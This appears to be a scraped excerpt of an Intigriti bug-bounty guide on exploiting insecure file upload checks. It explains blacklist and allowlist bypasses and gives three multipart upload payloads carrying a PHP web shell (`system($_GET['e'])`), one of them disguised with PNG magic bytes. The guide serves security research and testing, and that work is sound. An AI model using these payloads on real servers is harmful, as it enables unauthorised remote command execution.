# Intigriti - Insecure file uploads: advanced exploitation guide
Source: https://www.intigriti.com/researchers/blog/hacking-tools/insecure-file-uploads-a-complete-guide-to-finding-advanced-file-upload-vulnerabilities
Scraped: 2026-11-29 (from search excerpt)

## Blacklist vs whitelist detection
TIP: upload a file with a RANDOM extension - if accepted, it's a BLACKLIST (bypassable with alt extensions); if rejected, it's a strict ALLOWLIST (need a parsing/regex flaw or content-type/magic-byte angle).

## Bypassing a blacklist
Alt executable extensions (.php5/.phtml/.pht/.phar), case, double extensions.

## Bypassing a whitelist
Exploit a loose regex (e.g. `\.jpg` matches anywhere -> `shell.php.jpg` or `shell.jpg.php`), or fall back to:
### Content-Type with whitelisted extension
If type is determined by content-type, keep a whitelisted EXTENSION but set a malicious content-type:
```
filename="intigriti.png"
Content-Type: application/x-php

<?php echo system($_GET['e']); ?>
```
### Content-Type with malicious extension
If content-type is validated, keep the malicious EXTENSION but set an allowed MIME:
```
filename="intigriti.php"
Content-Type: image/png

<?php echo system($_GET['e']); ?>
```
### Magic bytes
If validation is by magic bytes (file signature), prepend the signature to the payload:
```
filename="intigriti.php"
Content-Type: application/x-php

<89>PNG<0d><0a><1a><0a>
<?php echo system($_GET['e']); ?>
```
The file is detected as a PNG at validation but executes as PHP when requested (if served with .php / in a PHP-exec context).

## Key
Identify WHICH property is validated (extension / content-type / magic bytes), then target that specific check - and combine several bypasses against layered filters.
